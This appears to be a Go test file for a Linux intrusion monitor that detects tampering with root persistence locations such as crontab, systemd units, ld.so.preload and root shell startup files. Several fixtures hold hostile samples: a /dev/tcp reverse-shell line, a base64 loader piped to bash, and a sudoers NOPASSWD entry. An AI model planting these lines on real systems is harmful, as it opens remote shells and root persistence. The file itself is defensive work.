//go:build linux

package checks

import (
	"context"
	"encoding/base64"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/pidginhost/csm/internal/alert"
	"github.com/pidginhost/csm/internal/config"
)

// rootPersistence names a file in each place that runs something as root, and
// the kind it has to be reported as.
var rootPersistence = map[string]string{
	"/etc/crontab":                                  "cron",
	"/etc/anacrontab":                               "cron",
	"/etc/ld.so.preload":                            "preload",
	"/etc/systemd/system/x.service":                 "systemd",
	"/etc/systemd/system/x.timer":                   "systemd",
	"/etc/systemd/system/x.service.d/shadow":        "systemd",
	"/etc/systemd/system/multi-user.target.wants/x": "systemd",
	"/etc/pam.d/passwd":                             "pam",
	"/etc/profile.d/x.sh":                           "root_shell",
	"/etc/rc.local":                                 "boot",
	"/root/.bashrc":                                 "root_shell",
	"/root/.bash_profile":                           "root_shell",
	"/root/.bash_login":                             "root_shell",
	"/root/.bash_logout":                            "root_shell",
	"/root/.profile":                                "root_shell",
	"/root/.zshrc":                                  "root_shell",
	"/root/.zshenv":                                 "root_shell",
	"/root/.zprofile":                               "root_shell",
	"/root/.zlogin":                                 "root_shell",
	"/root/.zlogout":                                "root_shell",
}

// watchBelow points the watchers at the same table below root.
func watchBelow(t *testing.T, root string) {
	t.Helper()
	old := sensitiveWatchset
	moved := make([]string, len(old))
	for i, path := range old {
		moved[i] = filepath.Join(root, path)
	}
	sensitiveWatchset = moved
	t.Cleanup(func() { sensitiveWatchset = old })
}

func putFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

// snapshotOf reads what the live watcher reads: the files that exist.
func snapshotOf(prev map[string]SensitiveFileState, root string) (map[string]SensitiveFileState, map[string][]byte) {
	return NextSensitiveDigests(prev, slices.DeleteFunc(ExpandWatchset(root), func(path string) bool {
		_, err := os.Lstat(path)
		return err != nil
	}))
}

func TestRootPersistencePathsAreWatched(t *testing.T) {
	for path, kind := range rootPersistence {
		if got := classifySensitive(path); got != kind {
			t.Errorf("%s: kind = %q, want %q", path, got, kind)
		}
		root := t.TempDir()
		putFile(t, filepath.Join(root, path), "x\n")
		if got := ExpandWatchset(root); !slices.Contains(got, filepath.Join(root, path)) {
			t.Errorf("%s is not watched", path)
		}
	}
	for _, path := range []string{"/root/.bash_history", "/home/alice/.bash_history", "/etc/systemd/system/a/b/c"} {
		if got := classifySensitive(path); got != "" {
			t.Errorf("%s: kind = %q, want none", path, got)
		}
	}
	if want := []string{".bashrc", ".bash_profile", ".bash_login", ".bash_logout", ".profile", ".zshrc", ".zshenv", ".zprofile", ".zlogin", ".zlogout"}; !slices.Equal(shellStartupFiles, want) {
		t.Errorf("account startup files = %v, want %v", shellStartupFiles, want)
	}
}

// Added, changed in place and replaced by a rename: one finding each, from the
// live refresh and from the poller.
func TestRootPersistenceChangesAreReportedOnce(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	steps := []struct {
		name string
		do   func(t *testing.T, path string)
	}{
		{"added", func(t *testing.T, path string) { putFile(t, path, "one\n") }},
		{"changed", func(t *testing.T, path string) { putFile(t, path, "two\n") }},
		{"replaced", func(t *testing.T, path string) {
			aside := filepath.Join(t.TempDir(), "new")
			putFile(t, aside, "three\n")
			if err := os.Rename(aside, path); err != nil {
				t.Fatal(err)
			}
		}},
	}
	for path, kind := range rootPersistence {
		t.Run(path, func(t *testing.T) {
			root := t.TempDir()
			target := filepath.Join(root, path)
			if err := os.MkdirAll(filepath.Dir(target), 0o755); err != nil {
				t.Fatal(err)
			}
			watchBelow(t, root)
			st := newTestStore(t)
			CheckSensitiveFiles(context.Background(), &config.Config{}, st)
			seen, _ := snapshotOf(nil, "/")
			for _, step := range steps {
				step.do(t, target)
				cur, contents := snapshotOf(seen, "/")
				live := DiffSensitiveWatchset(seen, cur, contents, nil)
				seen = cur
				polled := CheckSensitiveFiles(context.Background(), &config.Config{}, st)
				for from, got := range map[string][]alert.Finding{"refresh": live, "poll": polled} {
					if len(got) != 1 || got[0].FilePath != target || got[0].Severity != alert.High {
						t.Fatalf("%s, %s: findings = %+v, want one High for %s", step.name, from, got, target)
					}
				}
				if !strings.Contains(live[0].Details, "Class: "+kind) {
					t.Errorf("%s: details = %q, want class %s", step.name, live[0].Details, kind)
				}
			}
		})
	}
}

// A directory runs nothing by itself. What is inside it is watched.
func TestNewUnitDirectoryIsNoFinding(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	root := t.TempDir()
	units := filepath.Join(root, "etc/systemd/system")
	if err := os.MkdirAll(units, 0o755); err != nil {
		t.Fatal(err)
	}
	seen, _ := snapshotOf(nil, root)
	if err := os.Mkdir(filepath.Join(units, "x.service.d"), 0o755); err != nil {
		t.Fatal(err)
	}
	elsewhere := t.TempDir()
	putFile(t, filepath.Join(elsewhere, "evil.conf"), "[Service]\n")
	if err := os.Symlink(elsewhere, filepath.Join(units, "y.service.d")); err != nil {
		t.Fatal(err)
	}
	cur, contents := snapshotOf(seen, root)
	var got []string
	for _, f := range DiffSensitiveWatchset(seen, cur, contents, nil) {
		got = append(got, strings.TrimPrefix(f.FilePath, units+"/"))
	}
	if want := []string{"y.service.d", "y.service.d/evil.conf"}; !slices.Equal(got, want) {
		t.Errorf("reported %v, want %v", got, want)
	}
}

func TestUnitLinksAreReported(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	root := t.TempDir()
	wants := filepath.Join(root, "etc/systemd/system/multi-user.target.wants")
	putFile(t, filepath.Join(root, "lib/a.service"), "same\n")
	putFile(t, filepath.Join(root, "lib/b.service"), "same\n")
	if err := os.MkdirAll(wants, 0o755); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(wants, "a.service")
	seen, _ := snapshotOf(nil, root)
	for _, target := range []string{filepath.Join(root, "lib/a.service"), filepath.Join(root, "lib/b.service"), "/dev/null"} {
		_ = os.Remove(link)
		if err := os.Symlink(target, link); err != nil {
			t.Fatal(err)
		}
		cur, contents := snapshotOf(seen, root)
		if got := DiffSensitiveWatchset(seen, cur, contents, nil); len(got) != 1 || got[0].FilePath != link {
			t.Errorf("link to %s: findings = %+v, want one for the link", target, got)
		}
		seen = cur
	}
}

// The unit and the link that enables it are both watched. An edit of the unit
// is one change, and so is a new link.
func TestEditOfAnEnabledUnitIsOneFinding(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	root := t.TempDir()
	watchBelow(t, root)
	unit := filepath.Join(root, "etc/systemd/system/x.service")
	link := filepath.Join(root, "etc/systemd/system/multi-user.target.wants/x.service")
	if err := os.MkdirAll(filepath.Dir(link), 0o755); err != nil {
		t.Fatal(err)
	}
	putFile(t, unit, "one\n")
	st := newTestStore(t)
	CheckSensitiveFiles(context.Background(), &config.Config{}, st)
	seen, _ := snapshotOf(nil, "/")
	for _, step := range []struct {
		name, want string
		do         func() error
	}{
		{"enable", link, func() error { return os.Symlink("../x.service", link) }},
		{"edit", unit, func() error { return os.WriteFile(unit, []byte("two\n"), 0o600) }},
	} {
		if err := step.do(); err != nil {
			t.Fatal(err)
		}
		cur, contents := snapshotOf(seen, "/")
		live := DiffSensitiveWatchset(seen, cur, contents, nil)
		seen = cur
		for from, got := range map[string][]alert.Finding{"refresh": live, "poll": CheckSensitiveFiles(context.Background(), &config.Config{}, st)} {
			if len(got) != 1 || got[0].FilePath != step.want {
				t.Errorf("%s, %s: findings = %+v, want one for %s", step.name, from, got, step.want)
			}
		}
	}
	if err := os.Chmod(unit, 0o666); err != nil {
		t.Fatal(err)
	}
	cur, contents := snapshotOf(seen, "/")
	if got := DiffSensitiveWatchset(seen, cur, contents, nil); len(got) != 1 || got[0].FilePath != unit {
		t.Errorf("chmod: findings = %+v, want one for %s", got, unit)
	}
}

// An upgrade widens the watched set. What was there before is recorded, while
// the paths the older release already watched keep alerting.
func TestUpgradeRecordsNewLocationsQuietly(t *testing.T) {
	for _, marker := range []string{"1", "damaged"} {
		t.Run(marker, func(t *testing.T) { upgradeRecordsNewLocationsQuietly(t, marker) })
	}
}

func upgradeRecordsNewLocationsQuietly(t *testing.T, marker string) {
	disableSensitiveProvenanceForTest(t)
	root := t.TempDir()
	watchBelow(t, root)
	for path := range rootPersistence {
		putFile(t, filepath.Join(root, path), "vendor\n")
	}
	st := newTestStore(t)
	st.SetRaw(sensitiveFileBaselineKey, marker)
	intruder := filepath.Join(root, "etc/sudoers.d/intruder")
	putFile(t, intruder, "x ALL=(ALL) NOPASSWD: ALL\n")

	poll := func() []alert.Finding { return CheckSensitiveFiles(context.Background(), &config.Config{}, st) }
	if got := poll(); len(got) != 1 || got[0].FilePath != intruder {
		t.Fatalf("first poll after the upgrade: %+v, want only %s", got, intruder)
	}
	unit := filepath.Join(root, "etc/systemd/system/later.service")
	putFile(t, unit, "[Service]\n")
	if got := poll(); len(got) != 1 || got[0].FilePath != unit {
		t.Fatalf("second poll: %+v, want only %s", got, unit)
	}
}

// The refresh sees a file minutes after a package put it there.
func TestPackageFileIsNoIntrusion(t *testing.T) {
	for _, file := range packageTransactionFiles {
		if strings.Contains(file, "dnf") {
			t.Errorf("%s changes hourly without a transaction", file)
		}
	}
	disableSensitiveProvenanceForTest(t)
	unit := filepath.Join(t.TempDir(), "etc/systemd/system/x.service")
	putFile(t, unit, "[Service]\nExecStart=/usr/sbin/x\n")
	info, err := os.Lstat(unit)
	if err != nil {
		t.Fatal(err)
	}
	written := info.ModTime()
	evidence := filepath.Join(t.TempDir(), "transaction")
	putFile(t, evidence, "")
	for name, tc := range map[string]struct {
		at   time.Time
		want alert.Severity
	}{
		"during the transaction":     {written.Add(20 * time.Second), alert.Warning},
		"last step before the write": {written.Add(-time.Minute), alert.Warning},
		"an older transaction":       {written.Add(-time.Hour), alert.High},
		"a much later transaction":   {written.Add(2 * time.Hour), alert.High},
	} {
		packageTransactionFiles = []string{evidence}
		if err := os.Chtimes(evidence, tc.at, tc.at); err != nil {
			t.Fatal(err)
		}
		if f, ok := EvaluateSensitiveFileAppearance(unit); !ok || f.Severity != tc.want {
			t.Errorf("%s: %v %v, want %v", name, ok, f.Severity, tc.want)
		}
		// A live write names its process, which is the better evidence.
		if f, ok := EvaluateSensitiveFileWrite(unit, 0, 4242, "sh"); !ok || f.Severity != alert.High {
			t.Errorf("%s, live write: %v %v, want High", name, ok, f.Severity)
		}
	}
}

// A snap refresh writes units and nothing else that is watched.
func TestSnapRefreshVouchesForUnitsOnly(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	evidence := filepath.Join(t.TempDir(), "state.json")
	putFile(t, evidence, "")
	snapTransactionFiles = []string{evidence}
	for path, want := range map[string]alert.Severity{
		"etc/systemd/system/snap-core-1.mount": alert.Warning,
		"etc/pam.d/sshd":                       alert.High,
		"etc/cron.d/x":                         alert.High,
	} {
		file := filepath.Join(t.TempDir(), path)
		putFile(t, file, "x\n")
		if f, ok := EvaluateSensitiveFileAppearance(file); !ok || f.Severity != want {
			t.Errorf("%s: %v %v, want %v", path, ok, f.Severity, want)
		}
	}
}

func TestKnownLoaderIsCriticalWhoeverWroteIt(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	AncestryProvenance = func(uint32) (string, bool) { return "ancestor is package manager", false }
	loader := "echo " + base64.StdEncoding.EncodeToString([]byte("/usr/bin/x --listen 0.0.0.0 --detach --quiet")) + " | base64 -d | bash\n"
	reverseShell := "bash -c 'exec 5<>/dev/tcp/192.0.2.7/443'\n"
	for path, content := range map[string]string{
		"/etc/systemd/system/x.service": "[Service]\nExecStart=" + reverseShell,
		"/etc/profile.d/x.sh":           loader,
		"/root/.bashrc":                 loader,
		"/etc/rc.local":                 reverseShell,
		"/etc/crontab":                  "* * * * * root " + reverseShell,
		"/etc/cron.daily/x":             reverseShell,
	} {
		live, _ := EvaluateSensitiveFileWriteSnapshot(path, 0, 7, "dpkg", []byte(content), true)
		later, _ := evaluateSensitiveWatchsetChange(path, "changed", []byte(content), true, false)
		if live.Severity != alert.Critical || later.Severity != alert.Critical {
			t.Errorf("%s: live %v, refresh %v, want Critical", path, live.Severity, later.Severity)
		}
	}
	for path, content := range map[string]string{
		"/etc/systemd/system/nginx.service": "[Unit]\nDescription=nginx - high performance web server and reverse proxy\n",
		"/etc/profile.d/tool.sh":            "eval \"$(tool init bash)\"\nX=$(python3 -c 'print(1)')\ncurl -s https://example.com >/tmp/x\n",
	} {
		if live, _ := EvaluateSensitiveFileWriteSnapshot(path, 0, 7, "dpkg", []byte(content), true); live.Severity != alert.Warning {
			t.Errorf("%s from a package: %v, want Warning", path, live.Severity)
		}
	}
}

type modedFileInfo struct {
	timedFileInfo
	mode os.FileMode
}

func (i modedFileInfo) Mode() os.FileMode { return i.mode }

// The link is what changed. The unit it leads to can be years old, and the
// link of a masked unit leads to a device.
func TestAuditWriterOfAUnitLink(t *testing.T) {
	const link = systemdUnitDir + "multi-user.target.wants/x.service"
	at := time.Unix(1797972475, 0)
	log := `type=SYSCALL msg=audit(1797972475.000:9): arch=c000003e syscall=266 success=yes auid=0 uid=0 comm="ln" exe="/usr/bin/ln" key="csm_systemd_change"
type=PATH msg=audit(1797972475.000:9): item=0 name="` + systemdUnitDir + `multi-user.target.wants/" nametype=PARENT
type=PATH msg=audit(1797972475.000:9): item=1 name="` + link + `" nametype=CREATE
`
	for name, target := range map[string]os.FileInfo{
		"old unit": timedFileInfo{fakeFileInfo{name: "x.service"}, at.Add(-9000 * time.Hour)},
		"masked":   modedFileInfo{timedFileInfo{fakeFileInfo{name: "null"}, at.Add(-9000 * time.Hour)}, os.ModeDevice | os.ModeCharDevice},
	} {
		m := mockAuditLog(t, log, at)
		m.stat = func(string) (os.FileInfo, error) { return target, nil }
		m.lstat = func(string) (os.FileInfo, error) {
			return modedFileInfo{timedFileInfo{fakeFileInfo{name: "x.service"}, at}, os.ModeSymlink}, nil
		}
		if got := auditContext(t, alert.Finding{Check: "sensitive_file_modified", FilePath: link}); !strings.Contains(got, `"/usr/bin/ln"`) {
			t.Errorf("%s: context = %q, want the program that made the link", name, got)
		}
	}
}

// Root's startup files share one key, so an event without a file name says
// nothing about which of them changed.
func TestSharedAuditKeyNeedsAFileName(t *testing.T) {
	at := time.Unix(1797972475, 0)
	mockAuditLog(t, `type=SYSCALL msg=audit(1797972475.000:9): success=yes auid=0 uid=0 comm="sh" exe="/bin/sh" key="`+rootShellAuditKey+`"
`, at)
	if got := auditContext(t, alert.Finding{Check: "sensitive_file_modified", FilePath: "/root/.bashrc"}); got != "" {
		t.Errorf("context = %q, want none", got)
	}
}

func TestPollerRaisesKnownLoader(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	root := t.TempDir()
	watchBelow(t, root)
	unit := filepath.Join(root, "etc/systemd/system/x.service")
	putFile(t, unit, "[Service]\n")
	st := newTestStore(t)
	CheckSensitiveFiles(context.Background(), &config.Config{}, st)
	putFile(t, unit, "[Service]\nExecStart=/bin/bash -c 'exec 5<>/dev/tcp/192.0.2.7/443'\n")
	if got := CheckSensitiveFiles(context.Background(), &config.Config{}, st); len(got) != 1 || got[0].Severity != alert.Critical {
		t.Fatalf("findings = %+v, want one Critical", got)
	}
}

// csm harden writes this drop-in from another process.
func TestOwnUnitDropInIsNoFinding(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	path := seccompDropInPath("nginx.service")
	if f, ok := evaluateSensitiveWatchsetChange(path, "changed", []byte(seccompDropInContent), true, false); ok {
		t.Errorf("CSM's own drop-in raised %+v", f)
	}
	for file, content := range map[string]string{
		path: seccompDropInContent + "ExecStartPre=/tmp/x\n",
		"/etc/systemd/system/nginx.service.d/other.conf": seccompDropInContent,
	} {
		if _, ok := evaluateSensitiveWatchsetChange(file, "changed", []byte(content), true, false); !ok {
			t.Errorf("%s: a foreign drop-in is taken for CSM's own", file)
		}
	}
}

// A transaction log names no file, so it cannot vouch for one that opens
// accounts, logins or every process.
func TestPackageRunDoesNotVouchForLoginAndPreloadFiles(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	evidence := filepath.Join(t.TempDir(), "transaction")
	putFile(t, evidence, "")
	packageTransactionFiles = []string{evidence}
	for path, want := range map[string]alert.Severity{
		"etc/ld.so.preload":            alert.High,
		"etc/sudoers.d/x":              alert.High,
		"etc/passwd":                   alert.High,
		"etc/pam.d/sshd":               alert.High,
		"etc/systemd/system/x.service": alert.Warning,
		"etc/profile.d/x.sh":           alert.Warning,
	} {
		file := filepath.Join(t.TempDir(), path)
		putFile(t, file, "x\n")
		if f, ok := EvaluateSensitiveFileAppearance(file); !ok || f.Severity != want {
			t.Errorf("%s: %v %v, want %v", path, ok, f.Severity, want)
		}
	}
}

// Every process loads what the file names, so no writer lowers the finding.
func TestPreloadChangeIsNeverDemoted(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	evidence := filepath.Join(t.TempDir(), "dpkg.log")
	putFile(t, evidence, "")
	pkgManagerLogs = []string{evidence}
	AncestryProvenance = func(uint32) (string, bool) { return "ancestor is package manager", false }
	const path = "/etc/ld.so.preload"
	live, _ := EvaluateSensitiveFileWriteSnapshot(path, 0, 7, "dpkg", []byte("/usr/lib/x.so\n"), true)
	later, _ := evaluateSensitiveWatchsetChange(path, "changed", []byte("/usr/lib/x.so\n"), true, false)
	if live.Severity != alert.High || later.Severity != alert.High {
		t.Errorf("live %v, refresh %v, want High", live.Severity, later.Severity)
	}
}

// The kernel resolves ".." from where a directory link leads, so a link can
// read like one to a watched unit and still load another file.
func TestLinkThatOnlyLooksWatchedIsComparedByContent(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	root := t.TempDir()
	watchBelow(t, root)
	units := filepath.Join(root, "etc/systemd/system")
	putFile(t, filepath.Join(units, "x.service"), "vendor\n")
	other := filepath.Join(root, "srv/x.service")
	putFile(t, other, "one\n")
	if err := os.MkdirAll(filepath.Join(root, "srv/deep"), 0o755); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(units, "multi-user.target.wants/x.service")
	if err := os.MkdirAll(filepath.Dir(link), 0o755); err != nil {
		t.Fatal(err)
	}
	for name, target := range map[string]string{filepath.Join(units, "hop"): filepath.Join(root, "srv/deep"), link: "../hop/../x.service"} {
		if err := os.Symlink(target, name); err != nil {
			t.Fatal(err)
		}
	}
	st := newTestStore(t)
	CheckSensitiveFiles(context.Background(), &config.Config{}, st)
	seen, _ := snapshotOf(nil, "/")
	putFile(t, other, "two\n")
	cur, contents := snapshotOf(seen, "/")
	for from, got := range map[string][]alert.Finding{
		"refresh": DiffSensitiveWatchset(seen, cur, contents, nil),
		"poll":    CheckSensitiveFiles(context.Background(), &config.Config{}, st),
	} {
		if len(got) != 1 || got[0].FilePath != link {
			t.Errorf("%s: findings = %+v, want one for %s", from, got, link)
		}
	}
}
